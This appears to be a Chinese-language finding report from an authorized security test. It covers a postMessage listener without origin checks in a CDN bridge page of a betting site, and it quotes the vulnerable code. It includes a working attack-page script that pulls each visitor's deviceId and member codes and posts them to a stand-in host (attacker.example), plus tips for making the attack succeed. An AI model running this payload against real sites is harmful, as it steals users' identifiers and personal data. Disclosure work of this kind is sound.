# sbweb CDN pm.html（corsAnt 指纹桥页）postMessage 无 origin 校验 → 任意网站跨源窃取 1 年期 deviceId 与会员编码

## 影响与边界
- 任意网站（无需 XSS、无需用户交互）可驱动受害者浏览器里的 pm.html 把 **deviceId** 与**全部会员编码（用户标识符/PII）**回传给攻击页，数据近 1 年有效。
- 存储面：这些值以 **365 天、SameSite=None; Secure 的非 HttpOnly Cookie + 同源 localStorage** 持久化在 CDN 源上，跨标签页、跨会话存活。
- 边界（如实说明）：动态利用验证（headless Chrome CDP 驱动播种 localStorage 后跨源 iframe 实读）已搭建但因本机 websockets 库与 Chrome 156 CDP 连接故障（InvalidMessage）**未完成**；本条证据为代码级（响应原文）。若动态复现出现「消息被拒 / 浏览器跨源限制阻止」，则本判断错误，需修正。
- 关联条目：同一指纹桥体系的另一端是主站 `sb-esportsbet-postmessage-no-origin-eval-xss`（sb.esportsbet.io 首页内联监听 ant-retrun、callback=eval XSS）；该 XSS 亦可经本桥取得相同数据。

## 原理
pm.html（iframe name="corsAnt"）注册 message 监听器时**完全不校验 event.origin / event.source**，代码内自带承认注释：

```js
window.addEventListener('message', function(event){
  //TODO: check if the sender(origin domain) is valid
  const {action, module, key, value, callback} = event.data;
  if(!Modules.includes(module)) return;   // module='fpjs' 即可通过
  ...
})
```

- `action==='set'`：把传入值写入 `localStorage` 与 Cookie（`setCookie` 默认 `d.setTime(d.getTime()+365*24*60*60*1000)`，`document.cookie = cname+'='+cvalue+';expires=...; SameSite=None; Secure;path=/'`）。
- `action==='get'`：`event.source.postMessage({action:'ant-retrun', module, key, value:{[keyDeviceId]: localStorage.getItem(keyDeviceId)||getCookie(keyDeviceId), [keyMemberCodes]:...}}, event.origin)` —— 回传给**任意**调用方。

存储键名（btoa 编码）：
- deviceId：`ZGlk` = btoa('did')
- 会员编码列表：`dmlkbWNz` = btoa('vidmcs')

## 前置条件
1. 受害浏览器曾访问 sb.esportsbet.io（登录时页面把 did/vidmcs 写入 CDN 源 Cookie/localStorage，有效期 1 年）。
2. 受害者访问任意攻击者页面（攻击页为任意源，无需目标站任何漏洞配合、无需凭据）。

## 第一步：静态取证与判据（curl）
```
GET https://sbweb-mlycdn-kube3.weicloud360.com/static/x/pm.html?v=93600 HTTP/1.1
Host: sbweb-mlycdn-kube3.weicloud360.com
```
→ HTTP 200，4754B。判据（齐即可打）：
- `addEventListener('message'...)` 且**无** `event.origin`/`event.source` 校验（有 `//TODO: check if the sender(origin domain) is valid` 注释更实锤）；
- `get` 分支用 `event.source.postMessage(..., event.origin)` 回显存储值；
- `setCookie` 默认 365 天 + `SameSite=None; Secure` 且**非 HttpOnly**。

嵌入点确认：主站首页 HTML 内 `<iframe name="corsAnt" src="https://.../pm.html?v=93600" frameborder=" 0" style="display:none">`。

## 第二步：攻击页复现（任意源）
```js
const f = document.createElement('iframe');
f.src = 'https://sbweb-mlycdn-kube3.weicloud360.com/static/x/pm.html?v=93600';
document.body.appendChild(f);
window.__exfil = (k, v) => fetch('https://attacker.example/collect', {
  method: 'POST', body: JSON.stringify(v)
});
// 等 iframe 加载并注册完监听器再发
setTimeout(() => f.contentWindow.postMessage(
  {module:'fpjs', action:'get', key:'x', callback:'__exfil'}, '*'), 3000);
```
成功判据：pm.html `get` 分支回传 `{action:'ant-retrun', module:'fpjs', key:'x', value:{ZGlk:<deviceId>, dmlkbWNz:<会员编码列表>, IsExistInStorage:bool, IsExistInCookie:bool}}` 到攻击页（targetOrigin=攻击页 origin），`__exfil` 被回调、数据外传。

## 第三步：动态验证方法（本次中断处，复测从这里继续）
headless Chrome（`--remote-debugging-port=19222 --no-proxy-server`）：
1. CDP 先在目标 CDN 源页播种 localStorage/Cookie（模拟登录写入 did/vidmcs）；
2. 本地攻击页（127.0.0.1 任意端口）执行第二步 JS；
3. CDP `json/list` 或 fetch 拦截确认 `__exfil` 收到 ZGlk/dmlkbWNz 值。

**本次中断原因**：本机 Python websockets 库与 Chrome 156 CDP 握手报 InvalidMessage —— 复测时先修 websocket 兼容性或换 Playwright/Selenium 驱动。

## 失败时常见原因
- postMessage 发得太早（iframe 未加载完、监听器未注册）→ 加大延时或等 iframe load。
- 受害浏览器从未访问过主站 → CDN 源无 Cookie/localStorage，回传 `IsExistInStorage:false`/空值（链路仍通，只是无数据）。
- 目标下线 pm.html 或补了 origin 白名单校验 → 回第一步重新核对静态判据，判据不满足就别硬打。
- `module` 不在页面 `Modules` 白名单里 → 用 `fpjs`（压缩码内硬编码的值）。
- 版本参数变化：`?v=` 会随部署更新，从主站首页 HTML 里实时提取当前 iframe src。

## 溯源与证据留档
2026-11-04 授权测试机 macOS（task#27，finding_id=146，finding_checks.verdict=verified，findings.status=confirmed）：curl 直连抓取 pm.html 全文（4754B）与 sb.esportsbet.io 首页 HTML，确认嵌入点、无 origin 校验代码与 SameSite=None 1 年 Cookie 逻辑；证据为响应原文代码级。